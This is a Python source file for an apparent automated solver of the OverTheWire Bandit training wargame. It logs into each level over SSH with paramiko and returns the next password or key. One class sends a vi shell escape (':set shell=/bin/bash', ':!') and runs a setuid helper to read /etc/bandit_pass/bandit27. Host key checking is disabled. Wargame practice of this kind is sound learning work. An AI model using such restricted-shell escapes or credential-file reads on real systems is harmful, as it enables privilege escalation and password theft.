
from pathlib import Path
import sys
import time
from typing import Optional, override
from paramiko.client import SSHClient, AutoAddPolicy
from paramiko.ssh_exception import AuthenticationException

from bandit_solve.authentication_method import AuthenticationMethod, Password, PrivateKey
from bandit_solve.exceptions import SolverNotFound
from bandit_solve.file_utils import read_file

# default vars
SOLVER_SCRIPT_DIR = "solver_scripts"
HOSTNAME = "bandit.labs.overthewire.org"
PORT = 2220

PRIVATE_KEY_LEVELS = {14,17,26}

# If a level takes more than 2 or 3 seconds to finish, better the user knows that
UNUSUALLY_LONG_LEVELS = {23: 60}

class Solver:
    """
    A SolverSession is the object responsible for solving a level.
    Given the authentication method into a level, its `solve()` function
    executes the related solver script to obtain the authentication method
    to the next level.
    """

    @property
    def solver_path(self):
        next_level = self.current_level + 1
        script_filename = f'solve_{self.current_level}_{next_level}.sh'
        path =  Path(f'./{SOLVER_SCRIPT_DIR}') / script_filename
        return str(path.resolve())

    @property
    def current_level(self) -> int:
        return self._current_level

    def __init__(
            self, 
            auth_method: AuthenticationMethod, 
            current_level: int = 0, 
            hostname=HOSTNAME, 
            port = PORT,
            ssh_client: Optional[SSHClient] = None
        ):
        """
        Initializes a single, self contained solver session for a given level.
        ---
        :param auth_method: The authentication method to use to log into the current level.
        :param current_level: The level to solve.
        :param hostname: The hostname of the bandit server, obviously defaults to "bandit.labs.overthewire.org"
        :param port: The port of the bandit server, defaults to 2220 because bandit uses it
        :param ssh_client: An optional SSHClient object to use for the session. If not provided, a new one will be created.
        """
        self._current_level = current_level
        self._auth_method = auth_method
        self._hostname = hostname
        self._port = port
        self._ssh_client = ssh_client if ssh_client is not None else SSHClient()
        self._ssh_client.set_missing_host_key_policy(AutoAddPolicy())

    @property
    def _level_user(self):
        return f'bandit{self._current_level}'

    def solve(self) -> AuthenticationMethod:
        """
        Solves the level and returns the authentication method for the next level.
        """

        ssh = self._ssh_client
        auth = self._auth_method
        next_level = self.current_level + 1

        if self.current_level in UNUSUALLY_LONG_LEVELS:
            seconds = UNUSUALLY_LONG_LEVELS[self.current_level]
            print(f"  executing solver from level {self.current_level}. Will take a max of {seconds} seconds to execute.")

        try:
            script_contents = read_file(self.solver_path)
        except FileNotFoundError:
            raise SolverNotFound(self.solver_path, self.current_level)

        try:
            ssh.connect(
                hostname=self._hostname,
                port=self._port,
                username=self._level_user,
                look_for_keys=False,
                allow_agent=False,
                **auth.paramiko_kwargs
            )
        except AuthenticationException:
            print(f"ERROR: Authentication into level {self.current_level} (bandit{self.current_level}) failed. Please check authentication method or solution to previous problem.")
            raise
            
        _, stdout, _ = ssh.exec_command(script_contents)
        raw_auth = stdout.read().decode()
        ssh.close()

        next_level = self.current_level + 1
        if next_level in PRIVATE_KEY_LEVELS:
            return PrivateKey(next_level, raw_auth)

        return Password(next_level, raw_auth)


class SpecialSolver26(Solver):
    """
    SpecialSolver26 is a special level where just executing a script won't work.
    """

    def __init__(self, auth_method: AuthenticationMethod, current_level: int = 0, hostname=HOSTNAME, port=PORT, ssh_client: SSHClient | None = None):
        super().__init__(auth_method, current_level, hostname, port, ssh_client)

    @override
    def solve(self):
        client = self._ssh_client
        auth = self._auth_method
        next_level = self.current_level + 1

        try:
            client.connect(
                hostname=self._hostname,
                port=self._port,
                username=self._level_user,
                look_for_keys=False,
                allow_agent=False,
                **auth.paramiko_kwargs
            )
        except AuthenticationException:
            print(f"ERROR: Authentication into level {self.current_level} (bandit{self.current_level}) failed. Please check authentication method or solution to previous problem.")
            raise

        channel = client.invoke_shell(term='linux', width=80, height=5)
        time.sleep(2)
        
        channel.send(b'v')
        channel.send(b':set shell=/bin/bash\r:!echo Password $(./bandit27-do cat /etc/bandit_pass/bandit27)\r')

        output = b''
        while channel.recv_ready():
            output += channel.recv(1024)
            time.sleep(0.1) # apparently mandatory sleep needed for the server to catch up

        haystack = output.decode('utf-8')
        divided_haystack = haystack.split('\r\n')
        password = ""
        for needle in reversed(divided_haystack):
            if needle.strip().startswith("Password"):
                password = needle.split()[1]
                break

        channel.close()
        client.close()

        next_level = self.current_level + 1
        return Password(next_level, password)



    
    